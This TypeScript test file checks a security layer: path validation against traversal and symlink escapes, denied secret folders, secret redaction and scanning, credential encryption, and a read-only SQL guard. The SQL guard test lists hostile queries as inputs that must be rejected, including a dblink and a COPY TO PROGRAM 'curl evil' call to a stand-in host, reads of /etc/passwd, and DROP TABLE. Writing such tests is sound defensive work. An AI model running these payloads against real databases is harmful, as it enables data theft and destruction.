import { test } from 'node:test';
import assert from 'node:assert/strict';
import * as fs from 'fs';
import * as os from 'os';
import * as path from 'path';
import { validateWorkerPath, resolveInside, isProtected, PathPolicyError, deniedReason, protectedZones } from '../common/paths';
import { redact, registerSecret, scanForSecrets, redactDeep } from '../common/redact';
import { encryptSecret, decryptSecret, stableHash } from '../common/crypto';
import { DataSourcesService } from '../datasources/datasources.service';

const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'hw-test-'));
const root = path.join(tmp, 'root');
const outside = path.join(tmp, 'outside');
fs.mkdirSync(path.join(root, 'proj'), { recursive: true });
fs.mkdirSync(outside, { recursive: true });
fs.symlinkSync(outside, path.join(root, 'escape'));

test('validateWorkerPath: accepts paths inside allowed roots', () => {
  assert.equal(validateWorkerPath(path.join(root, 'proj'), { roots: [root], mustExist: true }), fs.realpathSync(path.join(root, 'proj')));
  assert.equal(validateWorkerPath(path.join(root, 'new-dir/sub'), { roots: [root] }), path.join(fs.realpathSync(root), 'new-dir/sub'));
});

test('validateWorkerPath: rejects relative, traversal, outside roots and symlink escapes', () => {
  const code = (fn: () => unknown) => {
    try {
      fn();
    } catch (e) {
      return (e as PathPolicyError).code;
    }
    return 'accepted';
  };
  assert.equal(code(() => validateWorkerPath('proj', { roots: [root] })), 'path_not_absolute');
  assert.equal(code(() => validateWorkerPath(path.join(root, '../outside'), { roots: [root] })), 'path_outside_allowed_roots');
  assert.equal(code(() => validateWorkerPath('/etc', { roots: [root] })), 'path_outside_allowed_roots');
  assert.equal(code(() => validateWorkerPath(path.join(root, 'escape'), { roots: [root] })), 'path_outside_allowed_roots');
  assert.equal(code(() => validateWorkerPath(path.join(root, 'escape/child-not-yet-created'), { roots: [root] })), 'path_outside_allowed_roots');
  assert.equal(code(() => validateWorkerPath(path.join(root, 'proj\0x'), { roots: [root] })), 'path_invalid');
  assert.equal(code(() => validateWorkerPath(path.join(root, 'missing'), { roots: [root], mustExist: true })), 'path_missing');
});

test('folder policy: secrets, hidden folders, roots, homes and the app itself are not workspaces', () => {
  const base = fs.mkdtempSync(path.join(os.tmpdir(), 'hw-deny-'));
  const r = fs.realpathSync(base);
  for (const d of ['proj/src', '.ssh', 'bwdata-stack/x', 'alice/.ssh', 'alice/app', 'proj/.github', 'proj/.claude/skills', 'bob/app']) fs.mkdirSync(path.join(r, d), { recursive: true });
  fs.writeFileSync(path.join(r, 'bob/.bashrc'), '');
  const code = (p: string, purpose?: 'browse' | 'workspace') => {
    try {
      validateWorkerPath(p, { roots: [r], mustExist: true, purpose });
      return 'ok';
    } catch (e) {
      return (e as PathPolicyError).code;
    }
  };
  assert.equal(code(path.join(r, 'proj')), 'ok');
  assert.equal(code(path.join(r, 'alice/app')), 'ok');
  assert.equal(code(r), 'path_denied'); // the root itself
  assert.equal(code(r, 'browse'), 'ok'); // but it can be listed
  assert.equal(code(path.join(r, '.ssh')), 'path_denied');
  assert.equal(code(path.join(r, '.ssh'), 'browse'), 'path_denied');
  assert.equal(code(path.join(r, 'bwdata-stack/x'), 'browse'), 'path_denied');
  assert.equal(code(path.join(r, 'proj/.github')), 'path_denied');
  assert.match(deniedReason(path.join(r, 'alice'), [r]) ?? '', /folder home/); // holds .ssh
  assert.match(deniedReason(path.join(r, 'bob'), [r]) ?? '', /folder home/); // holds .bashrc
  assert.equal(deniedReason(path.join(r, 'proj'), [r]), null); // a project's own .claude/ settings are fine
  assert.equal(deniedReason(path.join(r, 'alice'), [r], 'browse'), null);
  // the app is off limits even under a broad root, except allowed roots inside it (data/repos)
  const [appRoot, dataDir] = protectedZones();
  const broad = path.dirname(appRoot);
  assert.match(deniedReason(appRoot, [broad], 'browse') ?? '', /aplikasi/);
  assert.match(deniedReason(path.join(dataDir, 'repos', 'x'), [broad], 'browse') ?? '', /aplikasi/);
  assert.equal(deniedReason(path.join(dataDir, 'repos', 'x'), [broad, path.join(dataDir, 'repos')]), null);
  fs.rmSync(base, { recursive: true, force: true });
});

test('resolveInside: blocks ../ and symlinks that leave the base dir', () => {
  assert.equal(resolveInside(root, 'proj'), fs.realpathSync(path.join(root, 'proj')));
  assert.throws(() => resolveInside(root, '../outside'), /keluar/);
  assert.throws(() => resolveInside(root, 'escape'), /keluar/);
  assert.throws(() => resolveInside(root, '/etc/passwd'), /keluar/);
});

test('isProtected: glob patterns for protected paths', () => {
  const p = ['.gitlab-ci.yml', 'infra/**', '.env*', 'secrets/'];
  assert.ok(isProtected('.gitlab-ci.yml', p));
  assert.ok(isProtected('infra/k8s/deploy.yaml', p));
  assert.ok(isProtected('.env.production', p));
  assert.ok(isProtected('secrets/key.pem', p));
  assert.ok(!isProtected('src/infra.ts', p));
  assert.ok(!isProtected('docs/.env-example.md', p));
});

test('redact: provider tokens, private keys, credentials in URLs and registered secrets', () => {
  const ghp = 'ghp_' + 'a'.repeat(36);
  const out = redact(`key=AKIAABCDEFGHIJKLMNOP gl=glpat-${'x'.repeat(22)} gh=${ghp} url=https://user:supersecret@host/x password: hunter2hunter2`);
  assert.ok(!out.includes('AKIAABCDEFGHIJKLMNOP'));
  assert.ok(!out.includes('glpat-xxxx'));
  assert.ok(!out.includes(ghp));
  assert.ok(!out.includes('supersecret'));
  assert.ok(!out.includes('hunter2hunter2'));
  const pem = '-----BEGIN RSA PRIVATE KEY-----\nMIIabc\n-----END RSA PRIVATE KEY-----';
  assert.equal(redact(pem), '[REDACTED:private_key]');
  registerSecret('db-pass-7f3a9c');
  assert.equal(redact('connecting with db-pass-7f3a9c now'), 'connecting with [REDACTED:credential] now');
  assert.deepEqual(redactDeep({ a: ['token=abcdef123456'], b: { c: 'db-pass-7f3a9c' } }), { a: ['token=[REDACTED]'], b: { c: '[REDACTED:credential]' } });
});

test('scanForSecrets: finds secrets in added diff lines with line numbers, preview is redacted', () => {
  const hits = scanForSecrets("const ok = 1;\nmodule.exports = { awsKey: 'AKIAABCDEFGHIJKLMNOP' };", 'src/config.js');
  assert.equal(hits.length, 1);
  assert.equal(hits[0].line, 2);
  assert.ok(!hits[0].preview.includes('AKIAABCDEFGHIJKLMNOP'));
  assert.equal(scanForSecrets('nothing to see here').length, 0);
});

test('credential encryption: AES-256-GCM round trip, random IV, tamper detection', () => {
  const a = encryptSecret('glpat-secret-value');
  const b = encryptSecret('glpat-secret-value');
  assert.notEqual(a, b);
  assert.equal(decryptSecret(a), 'glpat-secret-value');
  const raw = Buffer.from(a, 'base64');
  raw[raw.length - 1] ^= 0xff;
  assert.throws(() => decryptSecret(raw.toString('base64')));
});

test('stableHash is independent of key order', () => {
  assert.equal(stableHash({ a: 1, b: { c: 2, d: [1, 2] } }), stableHash({ b: { d: [1, 2], c: 2 }, a: 1 }));
  assert.notEqual(stableHash({ a: 1 }), stableHash({ a: 2 }));
});

test('SQL guard: only single read-only SELECT/WITH statements pass', () => {
  const v = (sql: string) => DataSourcesService.prototype.validateSql.call({}, sql);
  assert.equal(v('SELECT 1;'), 'SELECT 1');
  assert.ok(v('WITH t AS (SELECT 1 AS n) SELECT n FROM t'));
  assert.ok(v('-- comment\nSELECT city, count(*) FROM orders GROUP BY city'));
  // ordinary column and function names that only look like statements
  assert.ok(v("SELECT id, comment, replace(city, 'a', 'o') AS c, \"lock\", \"set\" FROM orders"));
  assert.ok(v('SELECT handler, security, call_count, load FROM agents'));
  assert.ok(v('EXPLAIN SELECT * FROM orders'));
  for (const bad of [
    'DELETE FROM orders',
    'SELECT 1; DROP TABLE orders',
    "UPDATE orders SET city = 'x'",
    'WITH x AS (DELETE FROM orders RETURNING *) SELECT * FROM x',
    'SELECT * INTO backup FROM orders /* create */ ; ',
    'SELECT pg_sleep(100)',
    "SELECT * FROM dblink('host=evil', 'select 1') AS t(a int)",
    "SELECT pg_read_file('/etc/passwd')",
    'COPY orders TO PROGRAM \'curl evil\'',
    '/* SELECT */ TRUNCATE orders',
    'SELECT * FROM orders FOR UPDATE',
    'SELECT pg_terminate_backend(pid) FROM pg_stat_activity',
    "SELECT set_config('transaction_read_only', 'off', false)",
    "SELECT lo_export(1, '/tmp/x')",
    'SELECT SLEEP (5)',
    "SELECT load_file('/etc/passwd')",
    "SELECT 1 INTO OUTFILE '/tmp/x'",
    'EXPLAIN ANALYZE DELETE FROM orders',
    '',
  ]) {
    assert.throws(() => v(bad), Error, `should reject: ${bad}`);
  }
});
